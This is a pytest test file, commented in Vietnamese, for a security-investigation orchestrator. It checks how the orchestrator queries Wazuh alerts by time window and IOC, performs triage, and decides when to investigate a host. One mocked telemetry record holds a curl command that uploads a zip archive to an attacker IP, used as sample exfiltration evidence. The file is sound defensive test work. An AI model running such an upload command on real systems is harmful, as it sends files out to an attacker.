import os
import sys
import tempfile
import json
from datetime import datetime, timezone, timedelta
import pytest

# Ensure repo root is in sys.path
REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
if REPO_ROOT not in sys.path:
    sys.path.insert(0, REPO_ROOT)

from orchestrator.wazuh_api_client import WazuhLiveClient
from orchestrator.analyst_debugger import debugger


class TestTimeBasedInvestigation:

    def setup_method(self):
        debugger.reset()

    # =========================================================================
    # 1. TEST BÀI TOÁN 1: ĐIỀU TRA QUÁ KHỨ (HISTORICAL ANCHORING)
    # =========================================================================
    def test_search_alerts_by_ioc_with_target_timestamp(self, monkeypatch):
        """
        Kiểm tra tìm kiếm sự cố quá khứ theo target_timestamp:
        Hệ thống PHẢI neo anchor vào target_timestamp thay vì datetime.now().
        """
        client = WazuhLiveClient(cfg={"timeout": 1})
        target_ioc = "40.80.148.42"
        past_target_time = "2026-10-15T14:30:00Z"

        captured_queries = []

        def fake_query_indexer(dsl_query, index_pattern=None):
            captured_queries.append(dsl_query)
            # Trả về 1 alert khớp thời gian quá khứ
            return [{
                "id": "past-alert-1",
                "timestamp": "2026-10-15T14:28:00Z",
                "data": {"srcip": target_ioc},
                "rule": {"description": "Historical Exploit Attempt"}
            }]

        monkeypatch.setattr(client, "_query_indexer", fake_query_indexer)

        hits = client.search_alerts_by_ioc(target_ioc, target_timestamp=past_target_time)

        assert len(hits) == 1
        assert hits[0]["id"] == "past-alert-1"

        # Kiểm tra query gửi đến Indexer phải có khoảng thời gian quanh 15/10/2026
        assert len(captured_queries) > 0
        filters = captured_queries[0]["query"]["bool"]["filter"]
        time_filter = [f for f in filters if "range" in f and "timestamp" in f["range"]][0]
        range_val = time_filter["range"]["timestamp"]
        
        assert "2026-10-15" in range_val["gte"]
        assert "2026-10-15" in range_val["lte"]

    # =========================================================================
    # 2. TEST BÀI TOÁN 2: TÌM KIẾM THEO TIME-WINDOW (ZERO-IOC HUNTING)
    # =========================================================================
    def test_search_alerts_by_time_window_zero_ioc(self, monkeypatch):
        """
        Kiểm tra hàm search_alerts_by_time_window:
        Cho phép tìm kiếm chỉ dựa vào start_time, end_time và ngưỡng level,
        không cần truyền IOC.
        """
        client = WazuhLiveClient(cfg={"timeout": 1, "severity_threshold": 7})
        start_time = "2026-10-15T14:00:00Z"
        end_time = "2026-10-15T15:00:00Z"

        captured_queries = []

        def fake_query_indexer(dsl_query, index_pattern=None):
            captured_queries.append(dsl_query)
            return [
                {"id": "alert-1", "rule": {"level": 12}, "data": {"srcip": "185.220.101.5"}, "timestamp": "2026-10-15T14:15:00Z"},
                {"id": "alert-2", "rule": {"level": 8}, "data": {"srcip": "185.220.101.5"}, "timestamp": "2026-10-15T14:10:00Z"}
            ]

        monkeypatch.setattr(client, "_query_indexer", fake_query_indexer)

        results = client.search_alerts_by_time_window(start_time, end_time, min_level=8)

        assert len(results) == 2
        assert len(captured_queries) == 1
        query_filter = captured_queries[0]["query"]["bool"]["filter"]
        
        # Kiểm tra điều kiện lọc
        level_filter = [f for f in query_filter if "range" in f and "rule.level" in f["range"]][0]
        assert level_filter["range"]["rule.level"]["gte"] == 8

    # =========================================================================
    # 3. TEST BÀI TOÁN 2: TRIAGE NODE TỰ ĐỘNG PHÁT HIỆN IOC TRONG TIME-FIRST
    # =========================================================================
    def test_triage_node_time_first_hunting_auto_resolves_ioc(self, monkeypatch):
        """
        Kiểm tra triage_node khi người dùng KHÔNG NHẬP IOC (ioc=None hoặc ""),
        chỉ nhập target_timestamp: Node phải tự động dò quét OpenSearch,
        trích xuất IP tấn công nguy hiểm nhất làm IOC và chạy tiếp đồ thị bình thường.
        """
        from orchestrator.nodes import triage_node
        from orchestrator.wazuh_api_client import WazuhLiveClient

        past_ts = "2026-10-15T14:30:00Z"
        mock_hunting_hits = [
            {
                "id": "hunt-alert-root",
                "timestamp": "2026-10-15T14:29:00Z",
                "agent": {"id": "005", "name": "db-server"},
                "data": {"srcip": "198.51.100.77", "dstip": "10.0.0.5"},
                "rule": {"id": 100100, "level": 12, "description": "Mshta execution"}
            }
        ]

        monkeypatch.setattr(WazuhLiveClient, "search_alerts_by_time_window", lambda self, *args, **kwargs: mock_hunting_hits)

        with tempfile.TemporaryDirectory() as tmp_dir:
            # State KHÔNG có IOC
            state = {
                "ioc": None,
                "target_timestamp": past_ts,
                "time_window_minutes": 20,
                "mode": "wazuh_live",
                "output_dir": tmp_dir
            }

            res = triage_node(state)

            # Node phải tự động nhận diện được attacker_ip và ioc từ cảnh báo tìm thấy
            assert res is not None
            assert res.get("attacker_ip") == "198.51.100.77" or res.get("ioc") == "198.51.100.77"
            assert res.get("matched_records_count") == 1

    # =========================================================================
    # 4. TEST BÀI TOÁN 3: ĐỌC NGƯỠNG ĐỘNG (KHÔNG CỐ ĐỊNH LEVEL 10)
    # =========================================================================
    def test_dynamic_severity_threshold_reads_config_and_env(self, monkeypatch):
        """
        Kiểm tra cơ chế đọc ngưỡng động:
        Không được hardcode số 10. Mặc định đọc từ config.json hoặc biến môi trường WAZUH_MIN_ALERT_LEVEL.
        """
        import importlib.util
        listener_path = os.path.join(REPO_ROOT, "scripts", "wazuh_alert_listener.py")
        spec = importlib.util.spec_from_file_location("wazuh_alert_listener", listener_path)
        listener = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(listener)

        # Mặc định đọc từ config.json (severity_threshold = 7)
        default_lvl = listener.get_default_min_level()
        assert default_lvl == 7  # Khớp với config.json, KHÔNG PHẢI hardcode 10!

        # Ưu tiên biến môi trường WAZUH_MIN_ALERT_LEVEL nếu có
        monkeypatch.setenv("WAZUH_MIN_ALERT_LEVEL", "5")
        assert listener.get_default_min_level() == 5
    # =========================================================================
    # 5. TEST KHẮC PHỤC LOOKBACK EARLY-EXIT KHI GẶP ALERT RÁC CẤP THẤP
    # =========================================================================
    def test_lookback_expands_past_low_severity_noise_to_find_breach(self, monkeypatch):
        """
        Kiểm tra cơ chế khắc phục Early-Exit:
        Nếu ở bước 1h chỉ có alert rác (level 3, Unknown Alert), hệ thống KHÔNG dừng lại,
        mà tiếp tục mở rộng sang 7 ngày để bắt được đợt tấn công thực sự (level 10).
        """
        client = WazuhLiveClient(cfg={"timeout": 1, "recent_hours": 1, "trigger_min_level": 10})
        target_ioc = "10.10.50.25"

        now = datetime.now(timezone.utc)
        noise_hit = {
            "id": "noise-1",
            "timestamp": (now - timedelta(minutes=20)).isoformat(),
            "data": {"srcip": target_ioc, "dstip": "10.10.40.10"},
            "rule": {"level": 3, "description": "Unknown Alert"}
        }

        breach_hit = {
            "id": "breach-1",
            "timestamp": (now - timedelta(hours=5)).isoformat(),
            "data": {"srcip": target_ioc, "dstip": "10.10.40.10"},
            "rule": {"level": 10, "description": "Data Exfiltration on Host"}
        }

        call_seq = [
            [noise_hit],
            [noise_hit, breach_hit]
        ]
        calls = []

        def mock_query(bounded_query):
            idx = len(calls)
            calls.append(bounded_query)
            if idx < len(call_seq):
                return call_seq[idx]
            return call_seq[-1]

        monkeypatch.setattr(client, "_query_indexer", mock_query)

        active_hits = client.search_alerts_by_ioc(target_ioc)

        # PHẢI mở rộng sang lần 2 (call count == 2), KHÔNG được dừng non ở lần 1
        assert len(calls) == 2
        hit_ids = [h["id"] for h in active_hits]
        assert "breach-1" in hit_ids
        assert client.last_search.get("status") == "matched"

    # =========================================================================
    # 6. TEST KHẮC PHỤC PLAYBOOK SUPPRESSION KHI ĐÃ CÓ MÁY NẠN NHÂN CỤ THỂ
    # =========================================================================
    def test_playbook_network_does_not_suppress_host_investigation_when_victim_identified(self, monkeypatch):
        """
        Kiểm tra cơ chế chống triệt tiêu điều tra Host:
        Dù playbook ban đầu là Network (T1595), nếu đã nhận diện được máy nạn nhân cụ thể (10.10.40.10 / agent 005),
        hệ thống bắt buộc phải gán target_domains = ['host', 'network'] và không được SKIP host_node.
        """
        from orchestrator.nodes import triage_node, host_node

        with tempfile.TemporaryDirectory() as tmp_dir:
            now = datetime.now(timezone.utc)
            scan_alert = {
                "id": "scan-1",
                "timestamp": now.isoformat(),
                "agent": {"id": "005", "ip": "10.10.40.10"},
                "data": {"srcip": "10.10.50.25", "dstip": "10.10.40.10"},
                "rule": {"level": 10, "description": "Port scan against host"}
            }

            class MockWazuhClient:
                def __init__(self, *args, **kwargs):
                    self.last_search = {
                        "status": "matched",
                        "time_range": {"gte": (now - timedelta(hours=1)).isoformat(), "lte": now.isoformat()}
                    }
                    self.query_audit = []
                    self.cfg = {"trigger_min_level": 10}

                def search_alerts_by_ioc(self, ioc, **kwargs):
                    return [scan_alert]

                def enrich_endpoint_telemetry(self, dest_ip, **kwargs):
                    return [{
                        "timestamp": now.isoformat(),
                        "agent": {"id": "005"},
                        "data": {"win": {"eventdata": {"commandLine": "curl -F file=@leak.zip http://10.10.50.25"}}}
                    }]

            monkeypatch.setattr("orchestrator.wazuh_api_client.WazuhLiveClient", MockWazuhClient)

            state = {
                "ioc": "10.10.50.25",
                "mode": "wazuh_live",
                "output_dir": tmp_dir,
                "verification_chain": []
            }

            triage_res = triage_node(state)

            assert "host" in triage_res["target_domains"]
            assert "network" in triage_res["target_domains"]
            assert triage_res["investigation_tier"] == "full_ir"

            state.update(triage_res)
            host_res = host_node(state)
            assert host_res["host_evidence"].get("status") != "SKIPPED"

